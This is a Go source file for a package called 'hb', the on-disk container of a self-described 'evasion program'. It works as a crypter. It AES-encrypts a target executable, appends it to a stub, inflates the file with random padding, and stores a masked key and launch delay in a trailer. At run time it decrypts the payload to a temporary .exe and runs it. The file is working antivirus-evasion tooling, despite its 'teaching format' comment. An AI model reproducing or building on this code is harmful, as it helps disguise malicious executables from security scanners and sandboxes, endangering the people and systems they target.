// Package hb implements the on-disk container used by the evasion program.
//
// The container is intentionally simple. A stub executable is copied, the
// encrypted target is appended after it, optional padding is appended to
// inflate the file size, and a fixed-size trailer at the very end of the file
// records where the ciphertext lives and how to decrypt it.
//
// This is a teaching format, not a cryptographic standard. The key is stored
// in the trailer (lightly masked) because the stub must be able to run
// unattended. Do not treat this as a secure secret-storage scheme.
package hb

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"encoding/binary"
	"errors"
	"fmt"
	"io"
	mrand "math/rand"
	"os"
	"os/exec"
	"path/filepath"
	"time"
)

const (
	// Magic marks a valid trailer at the end of the container.
	Magic = "HBSTUB01"
	// TrailerSize is the fixed size of the trailer in bytes.
	// magic(8) + offset(8) + length(8) + nonce(12) + delay(4) + key(32).
	TrailerSize = 72
	// keyMask is applied to the stored AES key so it does not appear verbatim.
	keyMask = 0x5A
	// maxAddSizeMB caps --add-size so a typo cannot overflow the byte
	// calculation or accidentally fill the disk.
	maxAddSizeMB = 10 * 1024 // 10 GiB
)

// Meta describes where the encrypted payload is and how to open it.
type Meta struct {
	Offset uint64
	Length uint64
	Nonce  [12]byte
	Delay  uint32
	Key    [32]byte
}

// ReadMeta reads the trailer from exePath. It returns an error if the file
// does not contain a valid trailer, which callers use to tell "stub" mode
// apart from "command line" mode.
func ReadMeta(exePath string) (*Meta, error) {
	f, err := os.Open(exePath)
	if err != nil {
		return nil, err
	}
	defer f.Close()

	st, err := f.Stat()
	if err != nil {
		return nil, err
	}
	if st.Size() < TrailerSize {
		return nil, errors.New("file is too small to contain a trailer")
	}

	buf := make([]byte, TrailerSize)
	if _, err := f.ReadAt(buf, st.Size()-TrailerSize); err != nil {
		return nil, err
	}
	if string(buf[0:8]) != Magic {
		return nil, errors.New("no hidden payload")
	}

	m := &Meta{}
	m.Offset = binary.LittleEndian.Uint64(buf[8:16])
	m.Length = binary.LittleEndian.Uint64(buf[16:24])
	copy(m.Nonce[:], buf[24:36])
	m.Delay = binary.LittleEndian.Uint32(buf[36:40])
	for i := 0; i < 32; i++ {
		m.Key[i] = buf[40+i] ^ keyMask
	}

	// Sanity check so a corrupt trailer cannot make us read out of bounds.
	dataEnd := uint64(st.Size() - TrailerSize)
	if m.Offset > dataEnd || m.Length > dataEnd-m.Offset {
		return nil, errors.New("trailer points outside of the file")
	}
	return m, nil
}

// BuildEncrypted creates outPath from the given stub and plaintext target.
// addSizeMB is the amount of random padding to append.
func BuildEncrypted(stub, plain []byte, outPath string, delaySeconds uint32, addSizeMB uint32) (int64, error) {

	if len(stub) == 0 {
		return 0, errors.New("stub is empty")
	}
	if len(plain) == 0 {
		return 0, errors.New("target is empty")
	}
	if addSizeMB > maxAddSizeMB {
		return 0, fmt.Errorf("add-size must be <= %d MB", maxAddSizeMB)
	}

	key := make([]byte, 32)
	// rand.Read() return error and number of byte writting
	if _, err := rand.Read(key); err != nil {
		return 0, err
	}
	block, err := aes.NewCipher(key)
	if err != nil {
		return 0, err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return 0, err
	}
	nonce := make([]byte, gcm.NonceSize())
	if _, err := rand.Read(nonce); err != nil {
		return 0, err
	}
	ciphertext := gcm.Seal(nil, nonce, plain, nil)

	out, err := os.Create(outPath)
	if err != nil {
		return 0, err
	}

	// If anything below fails, remove the partial file instead of leaving a
	// corrupt container behind. success is set only once the file is complete.
	success := false
	defer func() {
		if !success {
			_ = os.Remove(outPath)
		}
	}()
	defer out.Close()

	if _, err := out.Write(stub); err != nil {
		return 0, err
	}
	offset := uint64(len(stub))
	if _, err := out.Write(ciphertext); err != nil {
		return 0, err
	}

	if addSizeMB > 0 {
		if err := writePadding(out, int64(addSizeMB)*1024*1024); err != nil {
			return 0, err
		}
	}

	trailer := make([]byte, TrailerSize)
	copy(trailer[0:8], Magic)
	binary.LittleEndian.PutUint64(trailer[8:16], offset)
	binary.LittleEndian.PutUint64(trailer[16:24], uint64(len(ciphertext)))
	copy(trailer[24:36], nonce)
	binary.LittleEndian.PutUint32(trailer[36:40], delaySeconds)
	for i := 0; i < 32; i++ {
		trailer[40+i] = key[i] ^ keyMask
	}
	if _, err := out.Write(trailer); err != nil {
		return 0, err
	}
	if err := out.Sync(); err != nil {
		return 0, err
	}

	st, err := out.Stat()
	if err != nil {
		return 0, err
	}
	success = true
	return st.Size(), nil
}

var paddingSource = mrand.New(mrand.NewSource(time.Now().UnixNano()))

func writePadding(w io.Writer, total int64) error {
	const chunk = 1 << 20 // 1M
	buf := make([]byte, chunk)
	written := int64(0)
	for written < total {
		n := int64(chunk)
		if total-written < n {
			n = total - written
		}
		if _, err := paddingSource.Read(buf[:n]); err != nil {
			return err
		}
		if _, err := w.Write(buf[:n]); err != nil {
			return err
		}
		written += n
	}
	return nil
}

// Decrypt returns the plaintext target stored in the container at exePath.
func Decrypt(exePath string, m *Meta) ([]byte, error) {
	f, err := os.Open(exePath)
	if err != nil {
		return nil, err
	}
	defer f.Close()

	if m.Length > uint64(maxInt()) {
		return nil, errors.New("payload is too large for this platform")
	}
	ciphertext := make([]byte, int(m.Length))
	if _, err := f.ReadAt(ciphertext, int64(m.Offset)); err != nil {
		return nil, err
	}

	block, err := aes.NewCipher(m.Key[:])
	if err != nil {
		return nil, err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return nil, err
	}
	plain, err := gcm.Open(nil, m.Nonce[:], ciphertext, nil)
	if err != nil {
		return nil, fmt.Errorf("decrypt payload: %w", err)
	}
	return plain, nil
}

// PrepareExec writes the decrypted payload to a temporary .exe file and
// returns a started-ready command plus a cleanup function.
func PrepareExec(plain []byte) (*exec.Cmd, func(), error) {
	f, err := os.CreateTemp("", "hb-run-*.exe")
	if err != nil {
		return nil, nil, err
	}
	name := f.Name()
	cleanup := func() { _ = os.Remove(name) }

	if _, err := f.Write(plain); err != nil {
		f.Close()
		cleanup()
		return nil, nil, err
	}
	if err := f.Close(); err != nil {
		cleanup()
		return nil, nil, err
	}

	cmd := exec.Command(name)
	cmd.Stdin = os.Stdin
	cmd.Stdout = os.Stdout
	cmd.Stderr = os.Stderr
	return cmd, cleanup, nil
}

// ResolveOutput returns a sensible output path when the user omits one.
func ResolveOutput(target, output string) string {
	if output != "" {
		return output
	}
	ext := filepath.Ext(target)
	return "obfuscated" + ext
}

func maxInt() int {
	return int(^uint(0) >> 1)
}
